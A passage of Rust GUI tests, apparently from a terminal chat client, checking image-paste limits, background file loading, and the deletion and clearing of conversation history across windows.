                demo.pending_images.is_empty(),
                "过期启动失败不能把 A 的图放回 B"
            );
        })
        .expect("window");
    let _ = store.delete(AgentKind::Claude.id(), &id_b);
    let _ = store.delete(AgentKind::Claude.id(), &id_c);
}

/// U79 A1：已有 4 张图片时再贴 10 张本地图片文件，只读第 1 张（在后台读），其余 9 张不读且提示超出上限。
#[gpui::test]
fn pasting_ten_images_with_four_pending_reads_only_one_and_reports_overflow(
    cx: &mut gpui::TestAppContext,
) {
    use crate::clipboard_image::{MAX_CHAT_IMAGES, PastedImage};
    use gpui::{ClipboardEntry, ClipboardItem, ExternalPaths};

    let dir = tempfile::Builder::new()
        .prefix("zeeterm-u79-a1-paste-")
        .tempdir()
        .expect("tempdir");
    // 第 1 张是合法 PNG；第 2~10 张故意放超上限/坏文件，如果被读了就会报错而不是成功追加 1 张。
    let img = image::RgbaImage::from_pixel(2, 2, image::Rgba([10, 20, 30, 255]));
    let mut png = Vec::new();
    image::DynamicImage::ImageRgba8(img)
        .write_to(&mut std::io::Cursor::new(&mut png), image::ImageFormat::Png)
        .unwrap();
    let mut paths = Vec::new();
    let first = dir.path().join("ok-0.png");
    std::fs::write(&first, &png).unwrap();
    paths.push(first);
    for i in 1..10 {
        let bad = dir.path().join(format!("should-not-read-{i}.png"));
        // 空文件：如果被 load_image_file 读到就会返回 DecodeFailed 错误。
        std::fs::write(&bad, b"").unwrap();
        paths.push(bad);
    }

    let make_img = |n: u8| PastedImage {
        mime: "image/png".to_owned(),
        ext: "png",
        bytes: vec![n; 4],
        name: Some(format!("existing-{n}.png")),
    };

    cx.update(|cx| {
        gpui_kit::init(cx);
        crate::settings_store::AppSettings::init_for_test(cx);
    });
    let window = cx.add_window(|window, cx| {
        let mut demo = crate::agent_chat::AgentChatDemo::new(window, cx);
        demo.real = false;
        demo.pending_images = (0..4).map(make_img).collect();
        demo
    });

    let item = ClipboardItem {
        entries: vec![ClipboardEntry::ExternalPaths(ExternalPaths(paths.into()))],
    };
    window
        .update(cx, |demo, _window, cx| {
            assert!(demo.handle_clipboard_paste(&item, cx));
            assert_eq!(demo.loading_image_slots, 1);
            // 读文件在后台做：同步返回那一刻还没变成 5 张。
            assert_eq!(
                demo.pending_images.len(),
                4,
                "图片文件应在后台读，不能堵界面线程"
            );
        })
        .expect("window");

    cx.run_until_parked();
    window
        .update(cx, |demo, _, _| {
            assert_eq!(demo.pending_images.len(), MAX_CHAT_IMAGES);
            assert_eq!(
                demo.pending_images
                    .last()
                    .and_then(|img| img.name.as_deref()),
                Some("ok-0.png")
            );
            assert!(
                demo.footer_error.is_some(),
                "超出的 9 张未添加，底部应给出上限提示"
            );
        })
        .expect("window");
}

/// U79 A2：删除当前正在进行的对话会停掉回合、回到新对话，之后再聊也不会让旧记录重新出现。
#[gpui::test]
fn deleting_current_conversation_stops_turn_resets_chat_and_never_reappears(
    cx: &mut gpui::TestAppContext,
) {
    use super::{HistoryDraft, HistoryMessage, HistoryStore};

    if std::env::var_os("ZEETERM_DATA_DIR").is_none() {
        return;
    }
    let _guard = history_dir_test_guard();
    let store = HistoryStore::new(&crate::settings::data_dir());
    let id = super::history::allocate_history_id();
    store
        .save(
            AgentKind::Claude.id(),
            HistoryDraft {
                id: id.clone(),
                host_label: Some("web-1".to_owned()),
                anchor: None,
                usage: None,
                messages: vec![HistoryMessage::User {
                    text: "current chat".to_owned(),
                }],
            },
            Some("sess-cur".to_owned()),
            &[],
            1_000,
        )
        .expect("save");

    cx.update(|cx| {
        gpui_kit::init(cx);
        crate::settings_store::AppSettings::init_for_test(cx);
    });
    let window = cx.add_window(|window, cx| {
        let mut demo = crate::agent_chat::AgentChatDemo::new(window, cx);
        demo.real = true;
        demo.agent = AgentKind::Claude;
        demo
    });

    window
        .update(cx, |demo, _, cx| {
            demo.history_id = Some(id.clone());
            assert!(demo.chat.start_real_turn("正在跑的回合"));
            // 第一下武装删除，第二下真删。
            demo.delete_history(&id, cx);
            demo.delete_history(&id, cx);
            assert!(
                !demo.chat.is_running(),
                "删除当前对话必须先停掉正在进行的回合"
            );
            assert_eq!(demo.history_id, None, "删除当前对话后应回到新对话");
            assert!(
                demo.chat.messages.is_empty(),
                "删除当前对话后应清空当前消息"
            );
        })
        .expect("window");

    // 即使有迟到的保存也不会写回来。
    assert!(
        store.load(AgentKind::Claude.id(), &id).is_err(),
        "删除当前对话后旧记录不应再出现"
    );
}

/// U79 A2：一边删了同一条历史，另一边窗口不能再把它写回去，并提示该记录已被删除。
#[gpui::test]
fn deleting_in_one_window_blocks_other_window_save_and_notifies(cx: &mut gpui::TestAppContext) {
    use super::{HistoryDraft, HistoryMessage, HistoryStore};

    if std::env::var_os("ZEETERM_DATA_DIR").is_none() {
        return;
    }
    let _guard = history_dir_test_guard();
    let store = HistoryStore::new(&crate::settings::data_dir());
    let id = super::history::allocate_history_id();
    store
        .save(
            AgentKind::Claude.id(),
            HistoryDraft {
                id: id.clone(),
                host_label: None,
                anchor: None,
                usage: None,
                messages: vec![HistoryMessage::User {
                    text: "shared chat".to_owned(),
                }],
            },
            Some("sess-shared".to_owned()),
            &[],
            1_000,
        )
        .expect("save");

    cx.update(|cx| {
        gpui_kit::init(cx);
        crate::settings_store::AppSettings::init_for_test(cx);
    });
    let win_a = cx.add_window(|window, cx| {
        let mut demo = crate::agent_chat::AgentChatDemo::new(window, cx);
        demo.real = true;
        demo.agent = AgentKind::Claude;
        demo.history_id = Some(id.clone());
        demo
    });
    let win_b = cx.add_window(|window, cx| {
        let mut demo = crate::agent_chat::AgentChatDemo::new(window, cx);
        demo.real = true;
        demo.agent = AgentKind::Claude;
        demo.history_id = Some(id.clone());
        demo.chat.load_history(&[HistoryMessage::User {
            text: "shared chat".to_owned(),
        }]);
        demo
    });

    // 窗口 A 删除这条历史。
    win_a
        .update(cx, |demo, _, cx| {
            demo.delete_history(&id, cx);
            demo.delete_history(&id, cx);
        })
        .expect("win_a");

    // 窗口 B 尝试保存这条历史：不能写回，并要提示已被删除。
    win_b
        .update(cx, |demo, _, cx| {
            demo.save_history();
            demo.poll_host_events(cx);
        })
        .expect("win_b");
    std::thread::sleep(std::time::Duration::from_millis(80));
    win_b
        .update(cx, |demo, _, cx| {
            demo.poll_host_events(cx);
            assert!(
                demo.history_save
                    .as_ref()
                    .is_some_and(|n| n.text.contains("删除")
                        || n.text.to_ascii_lowercase().contains("deleted")),
                "另一边删了之后，本窗口必须提示已被删除，实际 = {:?}",
                demo.history_save
            );
        })
        .expect("win_b");

    assert!(
        store.load(AgentKind::Claude.id(), &id).is_err(),
        "另一个窗口不能把已删除的历史写回磁盘"
    );
}

/// U79 A2：打开历史列表在后台读文件，关掉面板后旧结果丢掉。
#[gpui::test]
fn history_list_loads_in_background_and_drops_stale_results(cx: &mut gpui::TestAppContext) {
    use super::{HistoryDraft, HistoryMessage, HistoryStore};

    if std::env::var_os("ZEETERM_DATA_DIR").is_none() {
        return;
    }
    let _guard = history_dir_test_guard();
    let store = HistoryStore::new(&crate::settings::data_dir());
    let id = super::history::allocate_history_id();
    store
        .save(
            AgentKind::Claude.id(),
            HistoryDraft {
                id: id.clone(),
                host_label: None,
                anchor: None,
                usage: None,
                messages: vec![HistoryMessage::User {
                    text: "async row".to_owned(),
                }],
            },
            None,
            &[],
            1_000,
        )
        .expect("save");

    cx.update(|cx| {
        gpui_kit::init(cx);
        crate::settings_store::AppSettings::init_for_test(cx);
    });
    let window = cx.add_window(|window, cx| {
        let mut demo = crate::agent_chat::AgentChatDemo::new(window, cx);
        demo.real = true;
        demo.agent = AgentKind::Claude;
        demo
    });

    window
        .update(cx, |demo, _, cx| {
            demo.toggle_history(cx);
            assert!(
                demo.history_rows.is_empty(),
                "打开历史列表时不能在界面线程同步读盘"
            );
            // 读完前关掉面板：旧结果必须丢掉。
            demo.close_history();
        })
        .expect("window");

    cx.run_until_parked();
    window
        .update(cx, |demo, _, cx| {
            assert!(
                demo.history_rows.is_empty(),
                "关掉面板后旧的后台读取结果必须丢掉"
            );
            // 再重新打开并等后台读完，应看到条目。
            demo.toggle_history(cx);
        })
        .expect("window");
    cx.run_until_parked();
    window
        .update(cx, |demo, _, _| {
            assert!(
                demo.history_rows.iter().any(|r| r.id == id),
                "后台读完后应加载历史条目"
            );
        })
        .expect("window");
    let _ = store.delete(AgentKind::Claude.id(), &id);
}

/// U79 A2：设置页「清空历史」会停掉正在用的对话、回到新对话并拦住旧记录写回。
#[gpui::test]
fn clearing_history_from_settings_ends_active_conversation_and_blocks_rewrites(
    cx: &mut gpui::TestAppContext,
) {
    use super::{HistoryDraft, HistoryMessage, HistoryStore};

    if std::env::var_os("ZEETERM_DATA_DIR").is_none() {
        return;
    }
    let _guard = history_dir_test_guard();
    let store = HistoryStore::new(&crate::settings::data_dir());
    let id = super::history::allocate_history_id();
    store
        .save(
            AgentKind::Claude.id(),
            HistoryDraft {
                id: id.clone(),
                host_label: None,
                anchor: None,
                usage: None,
                messages: vec![HistoryMessage::User {
                    text: "before clear".to_owned(),
                }],
            },
            None,
            &[],
            1_000,
        )
        .expect("save");

    cx.update(|cx| {
        gpui_kit::init(cx);
        crate::settings_store::AppSettings::init_for_test(cx);
    });
    let window = cx.add_window(|window, cx| {
        let mut demo = crate::agent_chat::AgentChatDemo::new(window, cx);
        demo.real = true;
        demo.agent = AgentKind::Claude;
        demo.history_id = Some(id.clone());
        assert!(demo.chat.start_real_turn("清空前正在跑"));
        demo
    });

    // 模拟设置页点击「确认清空」。
    let _ = store.clear().expect("clear");

    window
        .update(cx, |demo, _, cx| {
            assert!(demo.sync_external_history_deletions(cx));
            assert!(!demo.chat.is_running(), "清空历史后应停掉正在进行的回合");
            assert_eq!(demo.history_id, None, "清空历史后应回到新对话");
            assert!(demo.chat.messages.is_empty(), "清空历史后应清空当前消息");
            assert!(demo.history_save.is_some(), "清空历史后应给出提示");
        })
        .expect("window");
    assert!(
        store.load(AgentKind::Claude.id(), &id).is_err(),
        "清空后旧记录不能重新出现"
    );
}

/// 图片还在后台读时不能发送：不然这条消息没有图，图会跟着下一条走。读完、读失败、换对话之后都不再拦。
#[gpui::test]
fn sending_waits_until_pasted_images_are_loaded(cx: &mut gpui::TestAppContext) {
    use gpui::{ClipboardEntry, ClipboardItem, ExternalPaths};

    let dir = tempfile::Builder::new()
        .prefix("zeeterm-u79-g4-")
        .tempdir()
        .expect("tempdir");
    let img = image::RgbaImage::from_pixel(2, 2, image::Rgba([10, 20, 30, 255]));
    let good = dir.path().join("good.png");
    image::DynamicImage::ImageRgba8(img).save(&good).unwrap();
    let bad = dir.path().join("bad.png");
    std::fs::write(&bad, b"").unwrap();
    let paste = |path: &std::path::Path| ClipboardItem {
        entries: vec![ClipboardEntry::ExternalPaths(ExternalPaths(
            vec![path.to_path_buf()].into(),
        ))],
    };

    cx.update(|cx| {
        gpui_kit::init(cx);
        crate::settings_store::AppSettings::init_for_test(cx);
    });
    let window = cx.add_window(|window, cx| {
        let mut demo = crate::agent_chat::AgentChatDemo::new(window, cx);
        demo.real = false;
        demo
    });
    let sent = |demo: &crate::agent_chat::AgentChatDemo| demo.chat.messages.len();

    let before = window
        .update(cx, |demo, window, cx| {
            let before = sent(demo);
            demo.input
                .update(cx, |input, cx| input.set_value("看这张图", window, cx));
            assert!(demo.handle_clipboard_paste(&paste(&good), cx));
            demo.send(window, cx);
            assert_eq!(sent(demo), before, "图片没读完不能发出去");
            assert_eq!(demo.input.read(cx).value().to_string(), "看这张图");
            assert!(demo.footer_error.is_some(), "要说明为什么没发");
            before
        })
        .expect("window");
    cx.run_until_parked();
    window
        .update(cx, |demo, window, cx| {
            assert_eq!(demo.pending_images.len(), 1);
            assert!(demo.footer_error.is_none(), "读完后提示要收掉");
            demo.send(window, cx);
            assert!(sent(demo) > before);
            assert!(demo.pending_images.is_empty(), "图片跟着这条发出去了");

            // 换对话：没读完的那张作废，不再拦。
            demo.new_conversation(cx);
            assert!(demo.handle_clipboard_paste(&paste(&good), cx));
            demo.new_conversation(cx);
            assert_eq!(demo.loading_image_slots, 0);
            // 读失败：同样不再拦。
            assert!(demo.handle_clipboard_paste(&paste(&bad), cx));
        })
        .expect("window");
    cx.run_until_parked();
    window
        .update(cx, |demo, window, cx| {
            assert_eq!(demo.loading_image_slots, 0);
            assert!(demo.pending_images.is_empty());
            let before = sent(demo);
            demo.input
                .update(cx, |input, cx| input.set_value("没有图也能发", window, cx));
            demo.send(window, cx);
            assert!(sent(demo) > before);
        })
        .expect("window");
}
